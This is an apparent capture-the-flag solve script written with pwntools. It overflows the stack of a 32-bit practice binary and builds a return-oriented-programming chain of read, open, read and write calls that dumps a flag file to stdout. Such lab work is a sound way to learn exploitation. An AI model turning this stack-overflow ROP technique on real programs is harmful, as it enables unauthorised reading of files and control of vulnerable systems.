from pwn import *
import re

elf = ELF('./rop-2-32')

io = elf.process()

# function addresses
read_addr = elf.symbols['read']
open_addr = elf.symbols['open']
write_addr = elf.symbols['write']

# writable buffer address
buf = 0x804a040

# gadgets
pop_edi_ebp = 0x0804868a
pop_esi_edi_ebp = 0x08048689

# offset
payload = b"A" * 140

# read(0, buf, 4)
payload += p32(read_addr)
payload += p32(pop_esi_edi_ebp)
payload += p32(0) # file descriptor 0 for stdin
payload += p32(buf)
payload += p32(4) # read 4 bytes

# open(buf, 0)
payload += p32(open_addr)
payload += p32(pop_edi_ebp)
payload += p32(buf)
payload += p32(0) # O_RDONLY

# read(3, buf, 0x100)
payload += p32(read_addr)
payload += p32(pop_esi_edi_ebp)
payload += p32(3) # file descriptor 3 since 0, 1, and 2 are used
payload += p32(buf)
payload += p32(0x100) # read 256 bytes

# write(1, buf, 0x100)
payload += p32(write_addr)
payload += p32(0x0) # dummy return address
payload += p32(1) # file descriptor 1 for stdout
payload += p32(buf)
payload += p32(0x100) # write 256 bytes

io.sendline(payload)
sleep(0.5)
io.send(b"flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
